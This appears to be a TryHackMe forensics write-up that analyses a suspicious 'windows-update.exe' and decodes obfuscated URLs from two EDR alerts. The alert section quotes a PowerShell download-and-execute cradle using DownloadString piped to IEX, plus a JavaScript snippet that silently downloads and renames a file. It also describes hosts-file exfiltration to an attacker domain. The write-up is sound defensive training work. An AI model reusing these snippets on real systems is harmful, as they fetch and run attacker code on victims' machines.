# Shadow Trace | TryHackMe Writeup

- **Author:** [n1cebot](https://github.com/n1cebot)
- **Platform:** TryHackMe
- **Difficulty:** Easy
- **OS:** Windows
- **Room:** [Shadow Trace](https://tryhackme.com/room/shadowtrace)
- **Category:** Endpoint Forensics
- **Tools:** PEStudio, CyberChef

## Scenario

> It’s the middle of the night shift. You’re the only analyst in the SOC when a manager calls in urgently: a suspicious file was found on a user's machine and needs immediate review.
>
> You open the file and start digging. Something doesn’t look normal for a company updater, and at the same time, the EDR throws a couple of alerts.
>
> Your task: analyse the file, collect anything to identify it, gather any potential IOCs, correlate and analyse the alerts for potential malicious behaviour. It’s up to you to piece together what’s happening before it spreads further.

The room has two parts: static analysis of a suspicious "updater", and two EDR alerts with hidden URLs to decode.

## Questions

- **Q1.** What is the architecture of the binary file `windows-update.exe`?
- **Q2.** What is the hash (sha-256) of the file windows-update.exe?
- **Q3.** Identify the URL within the file to use it as an IOC
- **Q4.** With the URL identified, can you spot a domain that can be used as an IOC?
- **Q5.** Input the decoded flag from the suspicious domain
- **Q6.** What library related to socket communication is loaded by the binary?
- **Q7.** Can you identify the malicious URL from the trigger by the process `powershell.exe`?
- **Q8.** Can you identify the malicious URL from the alert triggered by chrome.exe?
- **Q9.** What's the name of the file saved in the alert triggered by chrome.exe?

## Initial Triage

The room provides the binary at `C:\Users\DFIRUser\Desktop\windows-update.exe`, along with a folder of DFIR tools.

![Desktop with the suspicious windows-update file](images/desktop-windows-update-file.png)

I opened the file in PEStudio to check its properties without running it. In the main summary view, the `file > type` row says it's a `[REDACTED]` (Q1) console application. I grabbed the SHA-256 hash from the same view: `[REDACTED]` (Q2).

![PEStudio summary view of windows-update.exe](images/pestudio-summary.png)

The version and description fields are empty, and there's no certificate, so the file isn't signed. That's strange for a company updater.

## Embedded URLs and Strings

Next I opened the **indicators** tab to see if PEStudio had extracted any URLs automatically. There was one under `string > url-pattern`: `[REDACTED]` (Q3). It points to another executable, so this file probably downloads something. The second `url-pattern` result was a private IP, `192.168.1.83`, but nothing in this view says what it's used for.

![PEStudio indicators tab with the extracted URL](images/pestudio-indicators.png)

To find more, I went to the **strings** tab. There are 1324 strings in there, so I copied everything into Notepad and searched for the domain from the Q3 URL. That quickly turned up a subdomain, `[REDACTED]` (Q4).

I kept going through the results and found the main domain again, this time without `http://` and with a strange path: random-looking letters and digits with a `=` at the end. That looked like Base64, so I decoded it in CyberChef with the `From Base64` recipe and got the flag, `[REDACTED]` (Q5).

![Strings from the binary in Notepad, searched for the domain](images/notepad-strings-search.png)

The strings around these results also show what the program probably does:

- It downloads a file, runs it and then deletes it (`[*] Downloading to:`, `[*] Executed file. Waiting...`, `[*] File deleted.`).
- It connects to `external-attacker.thm` on port 25.
- It reads the hosts file (`C:\Windows\System32\drivers\etc\hosts`) and sends it out over HTTP (`[+] Hosts file exfiltrated to http://`).

`external-attacker.thm` is another IOC, but my search didn't catch it because it's a completely different domain. It was just between the two results.

## Imported Libraries

For Q6 I switched to the **libraries** tab, which lists the DLLs used by the binary. The one described as "Windows Socket Library" is `[REDACTED]` (Q6).

![PEStudio libraries tab with three flagged DLLs](images/pestudio-libraries.png)

PEStudio also flagged `urlmon.dll` and `WININET.dll`. Both can be used to download files or send HTTP requests, so they fit the messages from the strings.

## EDR Alerts

The alerts are on a separate static site attached to the room. Both are marked as Critical and come from the same host, `WIN-SRV-01.tryhackme.local`, and the same account, shown as `CORPsvc_backup`. The name looks like a service account for backups, so it's weird to see Chrome running under it.

### PowerShell

The first alert was triggered by `powershell.exe`:

![EDR alert for powershell.exe](images/edr-alert-powershell.png)

```powershell
(new-object system.net.webclient).DownloadString([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("[REDACTED]"))) | IEX;
```

`DownloadString` gets the content of a URL as text, and `IEX` runs that text as PowerShell code, so nothing has to be saved to disk first. The URL is hidden as Base64. I used `From Base64` in CyberChef again and got `[REDACTED]` (Q7).

### Chrome

The alert triggered by `chrome.exe` used JavaScript, with the URL hidden as a list of ASCII character codes:

![EDR alert for chrome.exe](images/edr-alert-chrome.png)

```javascript
fetch([[REDACTED]].map(c=>String.fromCharCode(c)).join('')).then(r=>r.blob()).then(b=>{const u=URL.createObjectURL(b);const a=document.createElement('a');a.href=u;a.download='[REDACTED]';document.body.appendChild(a);a.click();a.remove();URL.revokeObjectURL(u);});
```

To decode it in CyberChef, I used the `From Charcode` recipe with the Delimiter set to `Comma` and the Base set to `10`. The result was `[REDACTED]` (Q8).

![CyberChef From Charcode recipe settings](images/cyberchef-from-charcode.png)

The rest of the snippet creates a link and clicks it by itself, so the user doesn't have to do anything. The name of the saved file is set in `a.download`. The URL ends in `.exe`, but the file gets saved locally as `[REDACTED]` (Q9), with a different name and extension.

## Connecting the File and the Alerts

Both URLs from the alerts use the same main domain as the URL and the subdomain from the binary, so the file and the alerts look related.

The shared domain is the only link I have, though. I can't tell from this data if `windows-update.exe` was ever on `WIN-SRV-01`, or if it started either of the two processes.

## Timeline

- **2025-10-03 03:13 UTC** - Compile timestamp of `windows-update.exe` (from the file itself, so it could be faked).
- **First alert** - PowerShell on `WIN-SRV-01` downloads code and runs it in memory.
- **1 hour later** - JavaScript in Chrome, on the same host and account, downloads a file from a URL ending in `.exe` and saves it under a different name.

The room generates the alert times when it's started, so I only used the gap between them.

## Lessons Learned

- The indicators tab in PEStudio doesn't show every domain from the file. It only caught the URL with `http://` and one IP address, and I found the other domains in the raw strings. Reading the lines around them helped too, because the messages there show what the program does step by step: download a file, run it, delete it.
- A URL ending in `.exe` doesn't have to return an executable. In the PowerShell alert, `DownloadString` gets text and `IEX` runs it as code, so the server most likely returns a script. Here the command itself told me more than the file extension.
